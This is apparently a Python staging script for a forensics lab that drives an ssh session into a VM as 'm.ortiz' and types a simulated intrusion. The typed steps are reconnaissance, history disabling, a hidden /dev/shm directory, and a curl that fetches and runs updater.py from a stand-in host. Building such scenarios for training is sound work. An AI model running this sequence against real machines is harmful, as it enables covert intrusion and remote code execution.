#!/usr/bin/env python3
"""The intruder, from outside the machine: an ssh login as m.ortiz, typed through a terminal.

Run in the container that hosts the VM, against the port QEMU forwards to the guest's sshd,
so that nothing of the staging is a process inside the machine whose memory is taken."""
import os
import pty
import select
import sys
import time


def drain(fd, seconds):
    end = time.time() + seconds
    while time.time() < end:
        ready, _, _ = select.select([fd], [], [], 0.2)
        if ready:
            try:
                sys.stdout.write(os.read(fd, 65536).decode(errors='replace'))
                sys.stdout.flush()
            except OSError:
                return


child, terminal = pty.fork()
if child == 0:
    os.execvp('ssh', ['ssh', '-tt', '-p', '2222', '-o', 'StrictHostKeyChecking=no',
                      '-o', 'UserKnownHostsFile=/dev/null', '-o', 'LogLevel=ERROR',
                      '-i', '/work/intruder', 'm.ortiz@127.0.0.1'])
drain(terminal, 8)
for line, pause in (('unset HISTFILE', 1), ('id', 1), ('cat /etc/hostname', 1), ('w', 1),
                    ('ss -lntp 2>/dev/null | head', 2),
                    ('mkdir -p /dev/shm/.cache && cd /dev/shm/.cache', 1),
                    ('curl -s -o updater.py http://203.0.113.77:8000/updater.py', 4),
                    ('python3 updater.py --install &', 9),
                    ('ls -la /dev/shm/.cache', 2)):
    os.write(terminal, line.encode() + b'\n')
    drain(terminal, pause)
open('/work/intruder.ready', 'w').close()
while True:
    drain(terminal, 30)
